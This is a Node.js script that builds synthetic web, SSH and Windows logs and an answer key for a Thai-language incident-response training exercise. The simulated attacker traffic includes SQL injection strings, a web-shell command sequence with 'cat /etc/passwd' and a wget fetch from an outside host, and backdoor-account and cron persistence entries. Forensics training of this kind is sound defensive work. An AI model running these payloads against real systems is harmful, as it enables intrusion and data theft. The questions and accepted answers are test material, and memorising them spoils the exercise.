// สร้าง log สังเคราะห์ (ข้อมูลจำลองทั้งหมด IP ใช้ช่วงตัวอย่าง RFC 5737) — รัน: node generate.mjs
import fs from 'node:fs'
let seed = 20261205
const rnd = () => { seed |= 0; seed = (seed + 0x6d2b79f5) | 0; let t = Math.imul(seed ^ (seed >>> 15), 1 | seed); t = (t + Math.imul(t ^ (t >>> 7), 61 | t)) ^ t; return ((t ^ (t >>> 14)) >>> 0) / 4294967296 }
const ri = (a, b) => a + Math.floor(rnd() * (b - a + 1))
const pick = (a) => a[Math.floor(rnd() * a.length)]
const p2 = (n) => String(n).padStart(2, '0')
const hms = (s) => `${p2(Math.floor(s / 3600))}:${p2(Math.floor(s / 60) % 60)}:${p2(s % 60)}`
const T = (h, m, s = 0) => h * 3600 + m * 60 + s
// เวลาปกติถ่วงน้ำหนักช่วงกลางวัน
const dayTime = () => { const r = rnd(); return r < 0.8 ? ri(T(8, 0), T(18, 30)) : ri(0, 86399) }
const out = (n, rows) => { rows.sort((a, b) => a[0] - b[0]); fs.writeFileSync(n, rows.map((r) => r[1]).join('\n') + '\n') }

// ============ WEB access.log ============
const ATT = '198.51.100.23', BOT = '192.0.2.60'
const normalIps = Array.from({ length: 24 }, (_, i) => `203.0.113.${20 + i}`)
const uas = ['Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/120.0', 'Mozilla/5.0 (iPhone; CPU iPhone OS 17_1) Safari/604.1', 'Mozilla/5.0 (X11; Linux x86_64) Firefox/121.0']
const web = []
const wl = (t, ip, m, path, st, by, ua, ref = '-') => web.push([t, `${ip} - - [05/Dec/2026:${hms(t)} +0700] "${m} ${path} HTTP/1.1" ${st} ${by} "${ref}" "${ua}"`])
for (let i = 0; i < 2100; i++) {
  const ip = pick(normalIps), ua = pick(uas), r = rnd()
  if (r < 0.3) wl(dayTime(), ip, 'GET', '/', 200, ri(4000, 5200), ua)
  else if (r < 0.6) wl(dayTime(), ip, 'GET', `/products.php?id=${ri(1, 60)}`, 200, ri(2500, 6000), ua, 'https://shop.example.test/')
  else if (r < 0.7) wl(dayTime(), ip, 'GET', pick(['/static/app.js', '/static/style.css', '/static/logo.png']), 200, ri(800, 40000), ua)
  else if (r < 0.8) wl(dayTime(), ip, 'GET', '/cart', 200, ri(1800, 3000), ua)
  else if (r < 0.88) wl(dayTime(), ip, 'POST', '/login', pick([200, 302, 302, 401]), ri(200, 900), ua)
  else if (r < 0.95) wl(dayTime(), ip, 'GET', `/api/items/${ri(1, 80)}`, 200, ri(300, 900), ua)
  else wl(dayTime(), ip, 'GET', pick(['/old-page', '/favicon.ico', '/apple-touch-icon.png']), 404, 162, ua)
}
for (let t = 0; t < 86400; t += 300) wl(t, '10.0.0.5', 'GET', '/health', 200, 2, 'kube-probe/1.28')
const botUa = 'Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)'
for (let i = 0; i < 260; i++) wl(dayTime(), BOT, 'GET', pick([`/products.php?id=${ri(1, 60)}`, '/robots.txt', '/', '/sitemap.xml', `/missing-${ri(1, 9)}`]), pick([200, 200, 200, 404]), ri(162, 5000), botUa)
// โจมตี
let t = T(2, 10, 0)
const words = ['admin', 'login', 'backup', 'wp-login.php', 'phpmyadmin', 'config.php', '.env', 'old', 'test', 'dev', 'api/v1', 'uploads', 'db.sql', 'server-status', 'cgi-bin', 'administrator', 'panel', 'setup.php', 'info.php', 'shell.php']
for (let i = 0; i < 160; i++) { t += ri(1, 2); const w = i < words.length ? words[i] : `${pick(words)}${ri(1, 99)}`; wl(t, ATT, 'GET', `/${w}`, w === 'admin' ? 403 : 404, 162, 'python-requests/2.31') }
t += 2; wl(t, ATT, 'GET', '/.git/config', 200, 312, 'python-requests/2.31'); wl(t + 1, ATT, 'GET', '/robots.txt', 200, 64, 'python-requests/2.31')
const sqls = ["1'", "1' OR '1'='1", "1' ORDER BY 5--", "1' ORDER BY 3--", "-1' UNION SELECT NULL,NULL,NULL--", "-1' UNION SELECT 1,version(),3--", "-1' UNION SELECT 1,table_name,3 FROM information_schema.tables--", "-1' UNION SELECT 1,concat(user,0x3a,pass),3 FROM users--"]
t = T(2, 20, 0)
for (let i = 0; i < 28; i++) { t += ri(10, 30); const q = encodeURIComponent(sqls[Math.min(i, 7)]); wl(t, ATT, 'GET', `/products.php?id=${q}`, i < 6 ? 500 : 200, i < 6 ? 540 : ri(9000, 52000), 'sqlmap/1.7.8#stable (https://sqlmap.org)') }
t = T(2, 40, 0); let posts = 0
for (let i = 0; i < 55; i++) { t += ri(4, 8); wl(t, ATT, 'POST', '/admin/login', 401, 310, 'python-requests/2.31'); posts++ }
t += 6; wl(t, ATT, 'POST', '/admin/login', 302, 0, 'python-requests/2.31'); posts++
wl(T(2, 50, 12), ATT, 'POST', '/admin/upload', 200, 88, 'Mozilla/5.0 (X11; Linux x86_64) Firefox/121.0')
for (const [i, c] of ['id', 'whoami', 'ls%20-la', 'cat%20/etc/passwd', 'uname%20-a', 'wget%20http://198.51.100.99/x'].entries()) wl(T(2, 52, 0) + i * 17, ATT, 'GET', `/uploads/s.php?cmd=${c}`, 200, ri(40, 1400), 'Mozilla/5.0 (X11; Linux x86_64) Firefox/121.0')
out('web-access.log', web)
const attWeb = web.filter((r) => r[1].startsWith(ATT))

// ============ AUTH.LOG ============
const A = '203.0.113.50'
const au = []
let pid = 2000
const al = (t, who, msg) => au.push([t, `Dec  5 ${hms(t)} shop-server ${who}[${pid += ri(1, 9)}]: ${msg}`])
for (let t0 = 0; t0 < 86400; t0 += 1800) { al(t0, 'CRON', 'pam_unix(cron:session): session opened for user root(uid=0) by (uid=0)'); al(t0 + 1, 'CRON', 'pam_unix(cron:session): session closed for user root') }
for (let i = 0; i < 14; i++) { const s = ri(T(8, 0), T(17, 30)); const port = ri(40000, 60000); al(s, 'sshd', `Accepted publickey for deploy from 10.0.0.12 port ${port} ssh2: ED25519 SHA256:abc123`); al(s + 1, 'systemd-logind', 'New session ' + ri(10, 99) + ' of user deploy.'); al(s + ri(60, 1800), 'sshd', `pam_unix(sshd:session): session closed for user deploy`) }
for (let i = 0; i < 9; i++) al(dayTime(), 'sudo', `   deploy : TTY=pts/0 ; PWD=/home/deploy ; USER=root ; COMMAND=${pick(['/usr/bin/systemctl restart nginx', '/usr/bin/apt update', '/usr/bin/tail /var/log/syslog'])}`)
for (let i = 0; i < 4; i++) al(dayTime(), 'sshd', `Failed password for deploy from 10.0.0.12 port ${ri(40000, 60000)} ssh2`)
const users = ['admin', 'test', 'oracle', 'ubuntu', 'user', 'ftp', 'git', 'postgres', 'guest', 'pi', 'support', 'ansible']
t = T(3, 30, 0); let fails = 0
for (let i = 0; i < 420; i++) { t += rnd() < 0.6 ? 1 : 0; const port = ri(30000, 65000); if (i % 7 === 3) al(t, 'sshd', `Failed password for root from ${A} port ${port} ssh2`); else al(t, 'sshd', `Failed password for invalid user ${pick(users)} from ${A} port ${port} ssh2`); fails++ }
for (let i = 0; i < 25; i++) al(t - 400 + i * 15, 'sshd', `Invalid user ${pick(users)} from ${A} port ${ri(30000, 65000)}`)
const ok = T(3, 41, 19)
al(ok, 'sshd', `Accepted password for deploy from ${A} port 51822 ssh2`)
al(ok + 1, 'systemd-logind', 'New session 41 of user deploy.')
al(T(3, 42, 30), 'sudo', '   deploy : TTY=pts/1 ; PWD=/home/deploy ; USER=root ; COMMAND=/usr/sbin/useradd -m -G sudo backup2')
al(T(3, 42, 31), 'useradd', 'new user: name=backup2, UID=1002, GID=1002, home=/home/backup2, shell=/bin/bash')
al(T(3, 42, 40), 'sudo', '   deploy : TTY=pts/1 ; PWD=/home/deploy ; USER=root ; COMMAND=/usr/bin/passwd backup2')
al(T(3, 44, 5), 'sudo', '   deploy : TTY=pts/1 ; PWD=/tmp ; USER=root ; COMMAND=/usr/bin/crontab -e')
for (let m = 46; m < 56; m++) al(T(3, m, 1), 'CRON', '(root) CMD (/tmp/.x/update >/dev/null 2>&1)')
al(T(3, 58, 0), 'sshd', `pam_unix(sshd:session): session closed for user deploy`)
out('auth.log', au)

// ============ WINDOWS Security.csv ============
const S = '192.0.2.99'
const win = []
const wr = (t, id, acct, ip, lt, d) => win.push([t, `2026-12-05 ${hms(t)},${id},${acct},${ip},${lt},${d}`])
const staff = ['somchai', 'malee', 'anan', 'niran', 'pimjai', 'kanya', 'wichai', 'suda', 'prasert', 'orn', 'tee', 'lek']
const spray = Array.from({ length: 28 }, (_, i) => ['hr-temp', 'sales01', 'sales02', 'it-helpdesk', 'reception', 'acct01', 'acct02', 'warehouse', 'driver01', 'marketing', 'intern01', 'intern02', 'lab01', 'lab02', 'qa01', 'qa02', 'dev01', 'dev02', 'fin01', 'fin02', 'hr01', 'hr02', 'legal', 'audit', 'guest01', 'support1', 'support2', 'ops01'][i])
const procs = ['C:\\Windows\\System32\\notepad.exe', 'C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe', 'C:\\Program Files\\Microsoft Office\\root\\Office16\\EXCEL.EXE', 'C:\\Windows\\System32\\svchost.exe', 'C:\\Windows\\explorer.exe']
for (let i = 0; i < 520; i++) wr(dayTime(), 4624, pick(staff), `10.0.0.${ri(20, 60)}`, pick([2, 3, 3, 7]), 'Logon success')
for (let i = 0; i < 40; i++) wr(dayTime(), 4625, pick(staff), `10.0.0.${ri(20, 60)}`, pick([2, 3]), 'Bad password')
for (let i = 0; i < 420; i++) wr(dayTime(), 4688, pick(staff), '-', 0, pick(procs))
for (let i = 0; i < 150; i++) wr(dayTime(), 4634, pick(staff), '-', 3, 'Logoff')
for (let i = 0; i < 220; i++) wr(dayTime(), 4769, pick(staff), `10.0.0.${ri(20, 60)}`, 0, `Service ticket ${pick(['HTTP/intranet', 'cifs/fs01', 'LDAP/dc01'])} enc=0x12`)
for (let i = 0; i < 8; i++) wr(dayTime(), 4672, 'it-admin', '-', 0, 'Special privileges assigned')
t = T(5, 15, 0); const seen = new Set(); let sprayFails = 0
for (const rep of [0, 1]) for (const a of spray) { t += ri(8, 20); wr(t, 4625, a, S, 3, 'Bad password'); seen.add(a); sprayFails++ }
wr(t + 30, 4624, 'hr-temp', S, 3, 'Logon success')
const spns = ['MSSQLSvc/db01:1433', 'HTTP/erp01', 'MSSQLSvc/db02:1433', 'cifs/bk01', 'HTTP/crm01', 'MSSQLSvc/dw01:1433']
const kt = T(5, 52, 0)
for (let i = 0; i < 30; i++) wr(kt + i * 2, 4769, 'hr-temp', S, 0, `Service ticket ${spns[i % spns.length]} enc=0x17`)
wr(T(6, 20, 14), 4624, 'svc-sql', '10.0.0.77', 3, 'Logon success (NTLM)')
wr(T(6, 20, 15), 4672, 'svc-sql', '-', 0, 'Special privileges assigned')
wr(T(6, 24, 3), 4720, 'svc-sql', '-', 0, 'User account created: helpdesk2')
wr(T(6, 24, 20), 4728, 'svc-sql', '-', 0, 'helpdesk2 added to group Domain Admins')
wr(T(6, 31, 40), 1102, 'svc-sql', '-', 0, 'The audit log was cleared')
win.sort((a, b) => a[0] - b[0])
fs.writeFileSync('win-security.csv', 'Time,EventID,Account,SourceIP,LogonType,Detail\n' + win.map((r) => r[1]).join('\n') + '\n')

// ============ เฉลย (คำนวณจากข้อมูลจริง) ============
const Q = (id, text, accept, hint, points = 10) => ({ id, text, accept: accept.map((x) => String(x).toLowerCase()), hint, points })
const sets = [
  { id: 'web', title: 'Web access log (nginx)', file: 'web-access.log', kind: 'web', story: 'ร้านค้าออนไลน์ shop.example.test แจ้งว่าเว็บช้าและพบไฟล์แปลกในโฟลเดอร์อัปโหลดเมื่อเช้า 5 ธ.ค. 2026 คุณได้ access log ทั้งวัน (~' + web.length + ' บรรทัด) มีทั้งผู้ใช้จริง บอตค้นหา และผู้โจมตี หาให้เจอว่าเกิดอะไรขึ้น', questions: [
    Q('w1', 'IP ของผู้โจมตีคืออะไร (พฤติกรรม: 404 ถล่ม ใช้เครื่องมือสคริปต์)', [ATT], 'นับ 404 ต่อ IP แล้วดู User-Agent ที่ไม่ใช่เบราว์เซอร์'),
    Q('w2', 'ผู้โจมตีเริ่มสแกนหาไฟล์ตอนกี่โมง (รูปแบบ HH:MM)', ['02:10'], 'กรอง IP ของผู้โจมตีแล้วดูบรรทัดแรก'),
    Q('w3', 'ไฟล์อ่อนไหวอะไรที่ผู้โจมตีเปิดได้จริง (ตอบ 200) จากการสแกน', ['/.git/config', '.git/config'], 'กรอง IP ผู้โจมตีและสถานะ 200'),
    Q('w4', 'หน้าใดมีช่องโหว่ SQL injection (ระบุชื่อไฟล์)', ['products.php', '/products.php'], 'ค้นเครื่องหมาย %27 หรือ UNION'),
    Q('w5', 'ผู้โจมตีส่ง POST /admin/login ทั้งหมดกี่ครั้ง (รวมครั้งที่สำเร็จ)', [posts], 'กรอง "POST /admin/login" + IP ผู้โจมตี แล้วดูจำนวนบรรทัดที่ตรง'),
    Q('w6', 'ชื่อ web shell ที่ผู้โจมตีอัปโหลด (ชื่อไฟล์)', ['s.php', '/uploads/s.php'], 'ค้น cmd='),
    Q('w7', '192.0.2.60 ยิงคำขอจำนวนมาก เป็นผู้โจมตีหรือไม่ (ตอบ yes หรือ no)', ['no', 'ไม่', 'ไม่ใช่'], 'ดู User-Agent และพฤติกรรม (รวมถึง path ที่ขอ)'),
  ] },
  { id: 'auth', title: 'Linux auth.log (sshd)', file: 'auth.log', kind: 'auth', story: 'เซิร์ฟเวอร์ shop-server ถูกแจ้งเตือนว่ามีบัญชีใหม่ที่ไม่มีใครสร้าง คุณได้ /var/log/auth.log ของวันที่ 5 ธ.ค. (~' + au.length + ' บรรทัด) วิเคราะห์ว่า ใครเข้ามา เข้าอย่างไร และทิ้งอะไรไว้', questions: [
    Q('a1', 'IP ของผู้เดารหัสผ่าน SSH คืออะไร', [A], 'นับ "Failed password" ต่อ IP'),
    Q('a2', 'ผู้โจมตีเข้าสำเร็จด้วยบัญชีใด', ['deploy'], 'หา "Accepted password" จาก IP ผู้โจมตี (ไม่ใช่ publickey)'),
    Q('a3', 'เข้าสำเร็จตอนกี่โมง (HH:MM:SS)', ['03:41:19'], 'บรรทัด Accepted password จาก IP ผู้โจมตี'),
    Q('a4', 'Failed password จาก IP ผู้โจมตีมีกี่บรรทัด', [fails], 'กรอง "Failed password" + IP แล้วนับ (ระวัง "Invalid user" เป็นอีกชนิดบรรทัด)'),
    Q('a5', 'บัญชีประตูหลังที่ผู้โจมตีสร้างชื่ออะไร', ['backup2'], 'ค้น useradd'),
    Q('a6', 'พาธโปรแกรมที่ถูกตั้งให้รันซ้ำทุกนาทีผ่าน cron', ['/tmp/.x/update'], 'ค้น CRON ที่ไม่ใช่ session'),
  ] },
  { id: 'win', title: 'Windows Security events (CSV)', file: 'win-security.csv', kind: 'win', story: 'องค์กรขนาดเล็กใช้ Active Directory พบว่ามีบัญชี helpdesk2 ใน Domain Admins ที่ไม่มีใครรู้จัก คุณได้ Event Log ที่ส่งออกของวันที่ 5 ธ.ค. (~' + win.length + ' แถว) คอลัมน์: Time, EventID, Account, SourceIP, LogonType, Detail', questions: [
    Q('n1', 'IP ที่ทำ password spraying คืออะไร', [S], 'หา 4625 ที่กระจายหลายบัญชีจาก IP ภายนอกวง 10.0.0.x'),
    Q('n2', 'บัญชีที่ถูกเดาสำเร็จ', ['hr-temp'], 'หา 4624 จาก IP ผู้โจมตี'),
    Q('n3', 'ผู้โจมตีเดารหัสกับกี่บัญชีที่ต่างกัน (นับจาก 4625 ของ IP นั้น)', [seen.size], 'นับชื่อบัญชีไม่ซ้ำในผลกรอง'),
    Q('n4', 'หลังเข้าได้ มี 4769 ถี่ผิดปกติ ชนิดการเข้ารหัสตั๋ว (enc=) คืออะไร (รูปแบบ 0xNN)', ['0x17'], 'ดูคอลัมน์ Detail ของ 4769 จากบัญชี hr-temp ตัวเลขนี้คือ RC4'),
    Q('n5', 'บัญชี service ใดที่ถูกใช้ login เข้า 10.0.0.77 ภายหลัง (น่าจะแคร็กรหัสได้)', ['svc-sql'], 'ดู 4624 จาก 10.0.0.77 ช่วงหลัง 06:00'),
    Q('n6', 'บัญชีประตูหลังที่ถูกเพิ่มเข้า Domain Admins', ['helpdesk2'], 'หา 4720 และ 4728'),
    Q('n7', 'EventID ที่บ่งชี้ว่าผู้โจมตีลบ audit log', ['1102'], 'หาแถวที่ Detail บอกว่า log ถูกล้าง'),
  ] },
]
fs.writeFileSync('workbench.json', JSON.stringify({ sets }, null, 1))
console.log({ web: web.length, auth: au.length, win: win.length, posts, fails, spray: seen.size, sprayFails })
